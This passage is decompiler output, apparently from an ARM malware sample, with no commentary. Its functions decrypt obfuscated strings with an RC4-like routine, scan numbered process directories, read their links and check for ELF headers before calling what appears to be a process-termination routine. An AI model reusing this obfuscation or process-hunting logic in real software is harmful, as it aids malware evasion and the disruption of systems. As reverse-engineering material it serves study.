              do {
                uVar17 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
                iVar7 = (iVar7 + 1) % 0x100;
                bVar2 = abStack_128[iVar7];
                bVar11 = bVar2 + bVar11;
                sVar1 = (short)iVar7 + (ushort)bVar11;
                sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
                bVar3 = abStack_128[sVar1];
                abStack_128[iVar7] = abStack_128[bVar11];
                cVar12 = bVar3 + cVar12;
                abStack_128[bVar11] = bVar2;
                if (-1 < (int)uVar4) {
                  uVar17 = uVar4 >> 0x1f | uVar4 << 1;
                }
                uVar20 = uVar20 - 1;
                uVar19 = abStack_128
                         [(uint)abStack_128[(byte)(cVar12 + bVar11)] + (uint)abStack_128[sVar1] &
                          0xff] ^ uVar17;
                uVar4 = uVar19 & 0xff;
                *pbVar21 = *pbVar21 ^ (byte)(uVar4 >> 4) ^
                           ((byte)(uVar19 << 3) | (byte)(uVar4 >> 5));
                pbVar21 = pbVar21 + 1;
                uVar4 = uVar17;
              } while (uVar20 != 0);
            }
            *(undefined1 *)(puVar15 + 0x77) = 0;
          }
          FUN_00061248(abStack_438,*(undefined4 *)(puVar15 + 0x74));
          iVar7 = FUN_0005a2d0();
          if (iVar7 != 0) {
            bVar16 = false;
            iVar8 = FUN_0005a320(iVar7);
            while (iVar8 != 0) {
              bVar16 = (bool)(*(byte *)(iVar8 + 0x13) - 0x30 < 10 | bVar16);
              iVar8 = FUN_0005a320(iVar7);
            }
            FUN_0005a27c(iVar7);
            puVar18 = DAT_000867ec;
            if (bVar16) {
              local_638._0_1_ = 0;
              if (*(char *)(DAT_000867ec + 0x43) != '\0') {
                FUN_00039a00(abStack_438);
                uVar20 = (uint)(ushort)puVar18[0x42];
                pbVar21 = *(byte **)(puVar18 + 0x40);
                FUN_00036ed0(abStack_238,abStack_438,0x100);
                if (uVar20 != 0) {
                  iVar7 = 0;
                  bVar11 = 0;
                  cVar12 = '\0';
                  uVar4 = 1;
                  do {
                    uVar17 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
                    iVar7 = (iVar7 + 1) % 0x100;
                    bVar2 = abStack_238[iVar7];
                    bVar11 = bVar2 + bVar11;
                    sVar1 = (short)iVar7 + (ushort)bVar11;
                    sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
                    bVar3 = abStack_238[sVar1];
                    abStack_238[iVar7] = abStack_238[bVar11];
                    cVar12 = bVar3 + cVar12;
                    abStack_238[bVar11] = bVar2;
                    if (-1 < (int)uVar4) {
                      uVar17 = uVar4 >> 0x1f | uVar4 << 1;
                    }
                    uVar20 = uVar20 - 1;
                    uVar19 = abStack_238
                             [(uint)abStack_238[(byte)(cVar12 + bVar11)] + (uint)abStack_238[sVar1]
                              & 0xff] ^ uVar17;
                    uVar4 = uVar19 & 0xff;
                    *pbVar21 = *pbVar21 ^ (byte)(uVar4 >> 4) ^
                               ((byte)(uVar19 << 3) | (byte)(uVar4 >> 5));
                    pbVar21 = pbVar21 + 1;
                    uVar4 = uVar17;
                  } while (uVar20 != 0);
                }
                *(undefined1 *)(puVar18 + 0x43) = 0;
              }
              uVar9 = FUN_000615fc(&local_638,*(undefined4 *)(puVar18 + 0x40));
              FUN_00061248(uVar9,pbVar22);
              if (*(char *)(puVar18 + 0x77) != '\0') {
                FUN_00039a00(abStack_438);
                uVar20 = (uint)(ushort)puVar18[0x76];
                pbVar21 = *(byte **)(puVar18 + 0x74);
                FUN_00036ed0(abStack_238,abStack_438,0x100);
                if (uVar20 != 0) {
                  iVar7 = 0;
                  bVar11 = 0;
                  cVar12 = '\0';
                  uVar4 = 1;
                  do {
                    uVar17 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
                    iVar7 = (iVar7 + 1) % 0x100;
                    bVar2 = abStack_238[iVar7];
                    bVar11 = bVar2 + bVar11;
                    sVar1 = (short)iVar7 + (ushort)bVar11;
                    sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
                    bVar3 = abStack_238[sVar1];
                    abStack_238[iVar7] = abStack_238[bVar11];
                    cVar12 = bVar3 + cVar12;
                    abStack_238[bVar11] = bVar2;
                    if (-1 < (int)uVar4) {
                      uVar17 = uVar4 >> 0x1f | uVar4 << 1;
                    }
                    uVar20 = uVar20 - 1;
                    uVar19 = abStack_238
                             [(uint)abStack_238[(byte)(cVar12 + bVar11)] + (uint)abStack_238[sVar1]
                              & 0xff] ^ uVar17;
                    uVar4 = uVar19 & 0xff;
                    *pbVar21 = *pbVar21 ^ (byte)(uVar4 >> 4) ^
                               ((byte)(uVar19 << 3) | (byte)(uVar4 >> 5));
                    pbVar21 = pbVar21 + 1;
                    uVar4 = uVar17;
                  } while (uVar20 != 0);
                }
                *(undefined1 *)(puVar18 + 0x77) = 0;
              }
              FUN_00061248(&local_638,*(undefined4 *)(puVar18 + 0x74));
              iVar7 = FUN_000617fc();
              *(undefined2 *)((int)&local_638 + iVar7) = 0x2f;
              iVar7 = FUN_000617fc(&local_638);
              *(undefined2 *)((int)&local_638 + iVar7) = 0x30;
              puVar10 = (undefined4 *)FUN_0005a858();
              *puVar10 = 0;
              iVar7 = FUN_00063010(&local_638,auStack_838,0x1ff);
              puVar18 = DAT_000867ec;
              if (iVar7 < 1) {
                local_638._0_1_ = 0;
                if (*(char *)(DAT_000867ec + 0x43) != '\0') {
                  FUN_00039a00(abStack_438);
                  uVar20 = (uint)(ushort)puVar18[0x42];
                  pbVar21 = *(byte **)(puVar18 + 0x40);
                  FUN_00036ed0(abStack_238,abStack_438,0x100);
                  if (uVar20 != 0) {
                    iVar7 = 0;
                    bVar11 = 0;
                    cVar12 = '\0';
                    uVar4 = 1;
                    do {
                      uVar17 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
                      iVar7 = (iVar7 + 1) % 0x100;
                      bVar2 = abStack_238[iVar7];
                      bVar11 = bVar2 + bVar11;
                      sVar1 = (short)iVar7 + (ushort)bVar11;
                      sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
                      bVar3 = abStack_238[sVar1];
                      abStack_238[iVar7] = abStack_238[bVar11];
                      cVar12 = bVar3 + cVar12;
                      abStack_238[bVar11] = bVar2;
                      if (-1 < (int)uVar4) {
                        uVar17 = uVar4 >> 0x1f | uVar4 << 1;
                      }
                      uVar20 = uVar20 - 1;
                      uVar19 = abStack_238
                               [(uint)abStack_238[(byte)(cVar12 + bVar11)] +
                                (uint)abStack_238[sVar1] & 0xff] ^ uVar17;
                      uVar4 = uVar19 & 0xff;
                      *pbVar21 = *pbVar21 ^ (byte)(uVar4 >> 4) ^
                                 ((byte)(uVar19 << 3) | (byte)(uVar4 >> 5));
                      pbVar21 = pbVar21 + 1;
                      uVar4 = uVar17;
                    } while (uVar20 != 0);
                  }
                  *(undefined1 *)(puVar18 + 0x43) = 0;
                }
                uVar9 = FUN_000615fc(&local_638,*(undefined4 *)(puVar18 + 0x40));
                FUN_00061248(uVar9,pbVar22);
                if (*(char *)(puVar18 + 0x77) != '\0') {
                  FUN_00039a00(abStack_438);
                  uVar20 = (uint)(ushort)puVar18[0x76];
                  pbVar21 = *(byte **)(puVar18 + 0x74);
                  FUN_00036ed0(abStack_238,abStack_438,0x100);
                  if (uVar20 != 0) {
                    iVar7 = 0;
                    bVar11 = 0;
                    cVar12 = '\0';
                    uVar4 = 1;
                    do {
                      uVar17 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
                      iVar7 = (iVar7 + 1) % 0x100;
                      bVar2 = abStack_238[iVar7];
                      bVar11 = bVar2 + bVar11;
                      sVar1 = (short)iVar7 + (ushort)bVar11;
                      sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
                      bVar3 = abStack_238[sVar1];
                      abStack_238[iVar7] = abStack_238[bVar11];
                      cVar12 = bVar3 + cVar12;
                      abStack_238[bVar11] = bVar2;
                      if (-1 < (int)uVar4) {
                        uVar17 = uVar4 >> 0x1f | uVar4 << 1;
                      }
                      uVar20 = uVar20 - 1;
                      uVar19 = abStack_238
                               [(uint)abStack_238[(byte)(cVar12 + bVar11)] +
                                (uint)abStack_238[sVar1] & 0xff] ^ uVar17;
                      uVar4 = uVar19 & 0xff;
                      *pbVar21 = *pbVar21 ^ (byte)(uVar4 >> 4) ^
                                 ((byte)(uVar19 << 3) | (byte)(uVar4 >> 5));
                      pbVar21 = pbVar21 + 1;
                      uVar4 = uVar17;
                    } while (uVar20 != 0);
                  }
                  *(undefined1 *)(puVar18 + 0x77) = 0;
                }
                puVar15 = &local_638;
                FUN_00061248(puVar15,*(undefined4 *)(puVar18 + 0x74));
                iVar7 = FUN_000617fc();
                *(undefined2 *)((int)puVar15 + iVar7) = 0x2f;
                iVar7 = FUN_000617fc(puVar15);
                *(undefined2 *)((int)puVar15 + iVar7) = 0x31;
                *puVar10 = 0;
                iVar7 = FUN_00063010(puVar15,auStack_838,0x1ff);
                if (iVar7 < 1) goto LAB_00046e2c;
              }
              puVar15 = DAT_000867ec;
              auStack_838[iVar7] = 0;
              if (*(char *)(DAT_000867ec + 0x93) != '\0') {
                FUN_00039a00(abStack_438);
                pbVar21 = *(byte **)(puVar15 + 0x90);
                uVar20 = (uint)(ushort)puVar15[0x92];
                FUN_00036ed0(abStack_238,abStack_438,0x100);
                if (uVar20 != 0) {
                  iVar7 = 0;
                  bVar11 = 0;
                  cVar12 = '\0';
                  uVar4 = 1;
                  do {
                    uVar17 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
                    iVar7 = (iVar7 + 1) % 0x100;
                    bVar2 = abStack_238[iVar7];
                    bVar11 = bVar2 + bVar11;
                    sVar1 = (short)iVar7 + (ushort)bVar11;
                    sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
                    bVar3 = abStack_238[sVar1];
                    abStack_238[iVar7] = abStack_238[bVar11];
                    cVar12 = bVar3 + cVar12;
                    abStack_238[bVar11] = bVar2;
                    if (-1 < (int)uVar4) {
                      uVar17 = uVar4 >> 0x1f | uVar4 << 1;
                    }
                    uVar20 = uVar20 - 1;
                    uVar19 = abStack_238
                             [(uint)abStack_238[(byte)(cVar12 + bVar11)] + (uint)abStack_238[sVar1]
                              & 0xff] ^ uVar17;
                    uVar4 = uVar19 & 0xff;
                    *pbVar21 = *pbVar21 ^ (byte)(uVar4 >> 4) ^
                               ((byte)(uVar19 << 3) | (byte)(uVar4 >> 5));
                    pbVar21 = pbVar21 + 1;
                    uVar4 = uVar17;
                  } while (uVar20 != 0);
                }
                *(undefined1 *)(puVar15 + 0x93) = 0;
              }
              iVar7 = FUN_000618b4(auStack_838,*(undefined4 *)(puVar15 + 0x90),5);
              if (iVar7 != 0) {
                local_3844 = local_3844 + 1;
              }
            }
          }
LAB_00046e2c:
          iVar7 = FUN_00061b70(auStack_383c);
          uVar20 = local_183c;
          if (iVar7 != 0) {
            uVar4 = FUN_000617fc(iVar7 + 1);
            if (uVar4 <= uVar20) {
              uVar17 = 0;
              puVar13 = local_1838;
              do {
                uVar19 = 0;
                if (uVar4 != 0) {
                  while( true ) {
                    puVar18 = (undefined2 *)(uint)*(byte *)(iVar7 + 1 + uVar19);
                    if (puVar18 != (undefined2 *)0x3f) {
                      puVar15 = (undefined2 *)(uint)(byte)puVar13[uVar19];
                    }
                    if (puVar18 != (undefined2 *)0x3f && puVar15 != puVar18) break;
                    uVar19 = uVar19 + 1;
                    if (uVar4 == uVar19) goto LAB_00046ec0;
                  }
                }
                if (uVar19 == uVar4) {
LAB_00046ec0:
                  if (uVar17 + uVar4 != -1) goto LAB_00046ed8;
                  break;
                }
                uVar17 = uVar17 + 1;
                puVar13 = puVar13 + 1;
              } while (uVar17 <= uVar20 - uVar4);
            }
            local_3844 = local_3844 + 1;
          }
LAB_00046ed8:
          if (local_3844 < 3) {
            piVar6 = (int *)thunk_FUN_0005b8cc(8);
            *piVar6 = iVar5;
            piVar6[1] = (int)DAT_000867f0;
            DAT_000867f0 = piVar6;
          }
          else {
            FUN_00060830(pbVar22);
            FUN_0005dc74();
          }
        }
      }
      goto LAB_0004639c;
    }
    FUN_0005a27c(iVar14);
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00046f10 @ 00046f10
// ---------------------------------------------------------

/* WARNING: Restarted to delay deadcode elimination for space: stack */

bool FUN_00046f10(undefined4 param_1,undefined4 *param_2)

{
  short sVar1;
  char cVar2;
  char cVar3;
  uint uVar4;
  undefined4 uVar5;
  int iVar6;
  ushort *puVar7;
  int *piVar8;
  undefined4 *puVar9;
  int iVar10;
  ushort *puVar11;
  int extraout_r1;
  byte bVar12;
  uint extraout_r2;
  int *piVar13;
  char cVar14;
  undefined1 *puVar15;
  int iVar16;
  int *piVar17;
  int iVar18;
  uint uVar19;
  uint uVar20;
  uint uVar21;
  uint uVar22;
  byte *pbVar23;
  uint uVar24;
  bool bVar25;
  undefined8 in_d16;
  undefined8 uVar26;
  undefined8 in_d18;
  undefined1 local_2128 [512];
  int local_1f28 [1792];
  undefined1 auStack_328 [512];
  undefined4 local_128 [4];
  ushort auStack_118 [6];
  undefined4 uStack_10c;
  undefined4 local_108 [3];
  ushort auStack_fc [6];
  ushort local_f0 [102];
  
  FUN_00045ef0();
  FUN_00061140(local_1f28,0,0x200);
  FUN_00061140(auStack_328,0,0x200);
  iVar6 = DAT_000867ec;
  if (*(char *)(DAT_000867ec + 0x86) != '\0') {
    FUN_00039a00(local_2128);
    uVar24 = (uint)*(ushort *)(iVar6 + 0x84);
    pbVar23 = *(byte **)(iVar6 + 0x80);
    FUN_00036ed0(local_128,local_2128,0x100);
    if (uVar24 != 0) {
      iVar10 = 0;
      bVar12 = 0;
      cVar14 = '\0';
      uVar4 = 1;
      do {
        iVar10 = (iVar10 + 1) % 0x100;
        cVar2 = *(char *)((int)local_128 + iVar10);
        bVar12 = cVar2 + bVar12;
        sVar1 = (short)iVar10 + (ushort)bVar12;
        iVar18 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar3 = *(char *)((int)local_128 + iVar18);
        *(undefined1 *)((int)local_128 + iVar10) = *(undefined1 *)((int)local_128 + (uint)bVar12);
        cVar14 = cVar3 + cVar14;
        *(char *)((int)local_128 + (uint)bVar12) = cVar2;
        uVar20 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar20 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar24 = uVar24 - 1;
        uVar4 = *(byte *)((int)local_128 +
                         ((uint)*(byte *)((int)local_128 + (uint)(byte)(cVar14 + bVar12)) +
                          (uint)*(byte *)((int)local_128 + iVar18) & 0xff)) ^ uVar20;
        uVar22 = uVar4 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar22 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar22 >> 5));
        pbVar23 = pbVar23 + 1;
        uVar4 = uVar20;
      } while (uVar24 != 0);
    }
    *(undefined1 *)(iVar6 + 0x86) = 0;
  }
  uVar5 = FUN_000615fc(local_1f28,*(undefined4 *)(iVar6 + 0x80));
  FUN_00061248(uVar5,param_1);
  if (*(char *)(iVar6 + 0xce) != '\0') {
    FUN_00039a00(local_2128);
    uVar24 = (uint)*(ushort *)(iVar6 + 0xcc);
    pbVar23 = *(byte **)(iVar6 + 200);
    FUN_00036ed0(local_128,local_2128,0x100);
    if (uVar24 != 0) {
      iVar10 = 0;
      bVar12 = 0;
      cVar14 = '\0';
      uVar4 = 1;
      do {
        iVar10 = (iVar10 + 1) % 0x100;
        cVar2 = *(char *)((int)local_128 + iVar10);
        bVar12 = cVar2 + bVar12;
        sVar1 = (short)iVar10 + (ushort)bVar12;
        iVar18 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar3 = *(char *)((int)local_128 + iVar18);
        *(undefined1 *)((int)local_128 + iVar10) = *(undefined1 *)((int)local_128 + (uint)bVar12);
        cVar14 = cVar3 + cVar14;
        *(char *)((int)local_128 + (uint)bVar12) = cVar2;
        uVar20 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar20 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar4 = uVar20;
        uVar24 = uVar24 - 1;
        uVar20 = *(byte *)((int)local_128 +
                          ((uint)*(byte *)((int)local_128 + (uint)(byte)(cVar14 + bVar12)) +
                           (uint)*(byte *)((int)local_128 + iVar18) & 0xff)) ^ uVar4;
        uVar22 = uVar20 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar22 >> 4) ^ ((byte)(uVar20 << 3) | (byte)(uVar22 >> 5));
        pbVar23 = pbVar23 + 1;
      } while (uVar24 != 0);
    }
    *(undefined1 *)(iVar6 + 0xce) = 0;
  }
  FUN_00061248(local_1f28,*(undefined4 *)(iVar6 + 200));
  iVar6 = FUN_000617fc();
  *(undefined1 *)((int)local_1f28 + iVar6) = 0;
  iVar6 = FUN_0005a914(local_1f28,0);
  if (iVar6 < 0) {
    return false;
  }
  iVar10 = FUN_00062fdc(iVar6,auStack_328,0x1ff);
  FUN_00062d9c(iVar6);
  iVar6 = DAT_000867ec;
  if (iVar10 == 0) {
    return false;
  }
  auStack_328[iVar10] = 0;
  if (*(char *)(DAT_000867ec + 0xfe) != '\0') {
    FUN_00039a00(local_2128);
    uVar24 = (uint)*(ushort *)(iVar6 + 0xfc);
    pbVar23 = *(byte **)(iVar6 + 0xf8);
    FUN_00036ed0(local_128,local_2128,0x100);
    if (uVar24 != 0) {
      iVar10 = 0;
      bVar12 = 0;
      cVar14 = '\0';
      uVar4 = 1;
      do {
        uVar20 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        iVar10 = (iVar10 + 1) % 0x100;
        cVar2 = *(char *)((int)local_128 + iVar10);
        bVar12 = cVar2 + bVar12;
        sVar1 = (short)iVar10 + (ushort)bVar12;
        iVar18 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar3 = *(char *)((int)local_128 + iVar18);
        *(undefined1 *)((int)local_128 + iVar10) = *(undefined1 *)((int)local_128 + (uint)bVar12);
        cVar14 = cVar3 + cVar14;
        *(char *)((int)local_128 + (uint)bVar12) = cVar2;
        if (-1 < (int)uVar4) {
          uVar20 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar24 = uVar24 - 1;
        uVar4 = *(byte *)((int)local_128 +
                         ((uint)*(byte *)((int)local_128 + (uint)(byte)(cVar14 + bVar12)) +
                          (uint)*(byte *)((int)local_128 + iVar18) & 0xff)) ^ uVar20;
        uVar22 = uVar4 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar22 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar22 >> 5));
        uVar4 = uVar20;
        pbVar23 = pbVar23 + 1;
      } while (uVar24 != 0);
    }
    *(undefined1 *)(iVar6 + 0xfe) = 0;
  }
  iVar10 = FUN_00061d14(auStack_328,*(undefined4 *)(iVar6 + 0xf8));
  if (iVar10 == 0) {
    return false;
  }
  iVar18 = FUN_00061c50(iVar10 + 5,&DAT_00014f1f);
  uVar5 = FUN_00060830(iVar10 + 5 + iVar18);
  *param_2 = uVar5;
  FUN_00061140(auStack_328,0,0x200);
  FUN_00061140(local_2128,0,0x200);
  if (*(char *)(iVar6 + 0x86) != '\0') {
    FUN_00039a00(local_1f28);
    uVar24 = (uint)*(ushort *)(iVar6 + 0x84);
    pbVar23 = *(byte **)(iVar6 + 0x80);
    FUN_00036ed0(local_128,local_1f28,0x100);
    if (uVar24 != 0) {
      iVar10 = 0;
      bVar12 = 0;
      cVar14 = '\0';
      uVar4 = 1;
      do {
        iVar10 = (iVar10 + 1) % 0x100;
        cVar2 = *(char *)((int)local_128 + iVar10);
        bVar12 = cVar2 + bVar12;
        sVar1 = (short)iVar10 + (ushort)bVar12;
        iVar18 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar3 = *(char *)((int)local_128 + iVar18);
        *(undefined1 *)((int)local_128 + iVar10) = *(undefined1 *)((int)local_128 + (uint)bVar12);
        cVar14 = cVar3 + cVar14;
        *(char *)((int)local_128 + (uint)bVar12) = cVar2;
        uVar20 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar20 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar4 = uVar20;
        uVar24 = uVar24 - 1;
        uVar20 = *(byte *)((int)local_128 +
                          ((uint)*(byte *)((int)local_128 + (uint)(byte)(cVar14 + bVar12)) +
                           (uint)*(byte *)((int)local_128 + iVar18) & 0xff)) ^ uVar4;
        uVar22 = uVar20 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar22 >> 4) ^ ((byte)(uVar20 << 3) | (byte)(uVar22 >> 5));
        pbVar23 = pbVar23 + 1;
      } while (uVar24 != 0);
    }
    *(undefined1 *)(iVar6 + 0x86) = 0;
  }
  uVar5 = FUN_000615fc(auStack_328,*(undefined4 *)(iVar6 + 0x80));
  FUN_00061248(uVar5,param_1);
  if (*(char *)(iVar6 + 0xe6) != '\0') {
    FUN_00039a00(local_1f28);
    uVar24 = (uint)*(ushort *)(iVar6 + 0xe4);
    pbVar23 = *(byte **)(iVar6 + 0xe0);
    FUN_00036ed0(local_128,local_1f28,0x100);
    if (uVar24 != 0) {
      iVar10 = 0;
      bVar12 = 0;
      cVar14 = '\0';
      uVar4 = 1;
      do {
        uVar20 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        iVar10 = (iVar10 + 1) % 0x100;
        cVar2 = *(char *)((int)local_128 + iVar10);
        bVar12 = cVar2 + bVar12;
        sVar1 = (short)iVar10 + (ushort)bVar12;
        iVar18 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar3 = *(char *)((int)local_128 + iVar18);
        *(undefined1 *)((int)local_128 + iVar10) = *(undefined1 *)((int)local_128 + (uint)bVar12);
        cVar14 = cVar3 + cVar14;
        *(char *)((int)local_128 + (uint)bVar12) = cVar2;
        if (-1 < (int)uVar4) {
          uVar20 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar24 = uVar24 - 1;
        uVar4 = *(byte *)((int)local_128 +
                         ((uint)*(byte *)((int)local_128 + (uint)(byte)(cVar14 + bVar12)) +
                          (uint)*(byte *)((int)local_128 + iVar18) & 0xff)) ^ uVar20;
        uVar22 = uVar4 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar22 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar22 >> 5));
        uVar4 = uVar20;
        pbVar23 = pbVar23 + 1;
      } while (uVar24 != 0);
    }
    *(undefined1 *)(iVar6 + 0xe6) = 0;
  }
  FUN_00061248(auStack_328,*(undefined4 *)(iVar6 + 0xe0));
  iVar6 = FUN_000617fc();
  auStack_328[iVar6] = 0;
  uVar24 = FUN_00063010(auStack_328,local_2128,0x1ff);
  if ((int)uVar24 < 1) {
    return 0 < (int)uVar24;
  }
  local_2128[uVar24] = 0;
  FUN_0006191c(param_2 + 3,local_2128);
  iVar6 = DAT_000867ec;
  if (*(char *)(DAT_000867ec + 0xf6) != '\0') {
    FUN_00039a00(local_1f28);
    uVar4 = (uint)*(ushort *)(iVar6 + 0xf4);
    pbVar23 = *(byte **)(iVar6 + 0xf0);
    FUN_00036ed0(local_128,local_1f28,0x100);
    if (uVar4 != 0) {
      iVar10 = 0;
      bVar12 = 0;
      cVar14 = '\0';
      uVar20 = 1;
      do {
        uVar22 = (uVar20 >> 0x1f | uVar20 << 1) ^ 0xd800a4;
        iVar10 = (iVar10 + 1) % 0x100;
        cVar2 = *(char *)((int)local_128 + iVar10);
        bVar12 = cVar2 + bVar12;
        sVar1 = (short)iVar10 + (ushort)bVar12;
        iVar18 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar3 = *(char *)((int)local_128 + iVar18);
        *(undefined1 *)((int)local_128 + iVar10) = *(undefined1 *)((int)local_128 + (uint)bVar12);
        cVar14 = cVar3 + cVar14;
        *(char *)((int)local_128 + (uint)bVar12) = cVar2;
        if (-1 < (int)uVar20) {
          uVar22 = uVar20 >> 0x1f | uVar20 << 1;
        }
        uVar4 = uVar4 - 1;
        uVar20 = *(byte *)((int)local_128 +
                          ((uint)*(byte *)((int)local_128 + (uint)(byte)(cVar14 + bVar12)) +
                           (uint)*(byte *)((int)local_128 + iVar18) & 0xff)) ^ uVar22;
        uVar21 = uVar20 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar21 >> 4) ^ ((byte)(uVar20 << 3) | (byte)(uVar21 >> 5));
        pbVar23 = pbVar23 + 1;
        uVar20 = uVar22;
      } while (uVar4 != 0);
    }
    *(undefined1 *)(iVar6 + 0xf6) = 0;
  }
  iVar6 = FUN_00061d14(param_2 + 3,*(undefined4 *)(iVar6 + 0xf0));
  if (iVar6 != 0) {
    param_2[2] = param_2[2] | 2;
  }
  iVar6 = FUN_0005a914(local_2128,0);
  if (-1 < iVar6) {
    iVar10 = FUN_00062fdc(iVar6,local_128,0x40);
    if (0 < iVar10) {
                    /* WARNING: Ignoring partial resolution of indirect */
      uVar4 = 0x464c457f;
      VectorCopyLong(in_d16,1,1);
      uVar26 = VectorUnzip(in_d18,1);
      puVar7 = (ushort *)uVar26;
      bVar25 = puVar7 == (ushort *)0x464c457f;
      if (bVar25) {
        puVar7 = auStack_118;
        uVar4 = (uint)auStack_118[0];
      }
      if (bVar25 && uVar4 == 2) {
        cVar14 = (char)puVar7[-6];
        puVar11 = auStack_fc;
        iVar10 = 0x20;
        if (cVar14 == '\x02') {
          puVar11 = local_f0;
          iVar10 = 0x38;
        }
        uVar4 = (uint)*puVar11;
        if (0x80 < uVar4) {
LAB_00047a88:
          FUN_00062d9c(iVar6);
LAB_00047a90:
          param_2[2] = param_2[2] | 1;
          goto LAB_000477dc;
        }
        uVar5 = *(undefined4 *)(puVar7 + 10);
        puVar9 = &uStack_10c;
        if (cVar14 == '\x02') {
          puVar9 = local_108;
        }
        if (cVar14 != '\x02') {
          uVar5 = 0;
        }
        FUN_00062f50(iVar6,puVar11,*puVar9,uVar5);
        if (-1 < extraout_r1) {
          piVar8 = local_1f28;
          iVar10 = FUN_00062fdc(iVar6,piVar8,iVar10 * uVar4);
          if (0 < iVar10) {
            if (uVar4 == 0) goto LAB_00047a88;
            uVar20 = 1;
            piVar17 = piVar8;
            do {
              piVar13 = piVar8;
              if (cVar14 == '\x02') {
                piVar13 = piVar17;
              }
              iVar10 = *piVar13;
              if (uVar4 <= uVar20) break;
              piVar17 = piVar17 + 0xe;
              piVar8 = piVar8 + 8;
              uVar20 = uVar20 + 1;
            } while (iVar10 != 3);
            FUN_00062d9c(iVar6);
            if (iVar10 == 3) goto LAB_000477dc;
            goto LAB_00047a90;
          }
        }
      }
    }
    FUN_00062d9c(iVar6);
  }
LAB_000477dc:
  iVar6 = DAT_000867ec;
  if (*(char *)(DAT_000867ec + 0x106) != '\0') {
    FUN_00039a00(local_1f28);
    pbVar23 = *(byte **)(iVar6 + 0x100);
    uVar4 = (uint)*(ushort *)(iVar6 + 0x104);
    FUN_00036ed0(local_128,local_1f28,0x100);
    if (uVar4 != 0) {
      iVar10 = 0;
      bVar12 = 0;
      cVar14 = '\0';
      uVar20 = 1;
      do {
        uVar22 = (uVar20 >> 0x1f | uVar20 << 1) ^ 0xd800a4;
        iVar10 = (iVar10 + 1) % 0x100;
        cVar2 = *(char *)((int)local_128 + iVar10);
        bVar12 = cVar2 + bVar12;
        sVar1 = (short)iVar10 + (ushort)bVar12;
        iVar18 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar3 = *(char *)((int)local_128 + iVar18);
        *(undefined1 *)((int)local_128 + iVar10) = *(undefined1 *)((int)local_128 + (uint)bVar12);
        cVar14 = cVar3 + cVar14;
        *(char *)((int)local_128 + (uint)bVar12) = cVar2;
        if (-1 < (int)uVar20) {
          uVar22 = uVar20 >> 0x1f | uVar20 << 1;
        }
        uVar4 = uVar4 - 1;
        uVar20 = *(byte *)((int)local_128 +
                          ((uint)*(byte *)((int)local_128 + (uint)(byte)(cVar14 + bVar12)) +
                           (uint)*(byte *)((int)local_128 + iVar18) & 0xff)) ^ uVar22;
        uVar21 = uVar20 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar21 >> 4) ^ ((byte)(uVar20 << 3) | (byte)(uVar21 >> 5));
        uVar20 = uVar22;
        pbVar23 = pbVar23 + 1;
      } while (uVar4 != 0);
    }
    *(undefined1 *)(iVar6 + 0x106) = 0;
  }
  piVar8 = (int *)FUN_00051c38(*(undefined4 *)(iVar6 + 0x100),&DAT_00014dfa);
  if (piVar8 == (int *)0x0) goto LAB_00047a14;
  iVar6 = piVar8[1];
  iVar10 = *piVar8;
  if (iVar6 < 1) {
LAB_000479fc:
    if (iVar10 != 0) goto LAB_00047a04;
  }
  else {
    iVar18 = 0;
    do {
      iVar16 = *(int *)(iVar10 + iVar18 * 4);
      uVar4 = FUN_000617fc(iVar16);
